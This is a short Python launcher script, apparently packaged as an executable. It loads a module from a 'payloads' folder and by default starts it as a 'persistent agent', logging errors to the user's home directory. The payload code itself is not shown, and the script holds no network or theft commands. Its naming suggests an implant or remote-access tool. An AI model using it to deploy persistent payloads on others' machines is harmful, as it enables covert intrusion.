# run_all.py - entry point for the exe
import sys
import os
import traceback

# Add payloads folder to sys.path so modules can be imported
payloads_dir = os.path.join(os.path.dirname(__file__), "payloads")
sys.path.insert(0, payloads_dir)

def log_error(err_msg):
    log_path = os.path.join(os.path.expanduser("~"), "agent_error.log")
    with open(log_path, "a") as f:
        f.write(f"{err_msg}\n")

# Import and run launcher
try:
    from payloads.launcher import main
except Exception as e:
    log_error(f"Import failed: {e}\n{traceback.format_exc()}")
    sys.exit(1)

if __name__ == "__main__":
    try:
        # By default, run as persistent agent
        if len(sys.argv) == 1:
            sys.argv.append("agent")
        main()
    except Exception as e:
        log_error(f"Main execution failed: {e}\n{traceback.format_exc()}")
        sys.exit(1)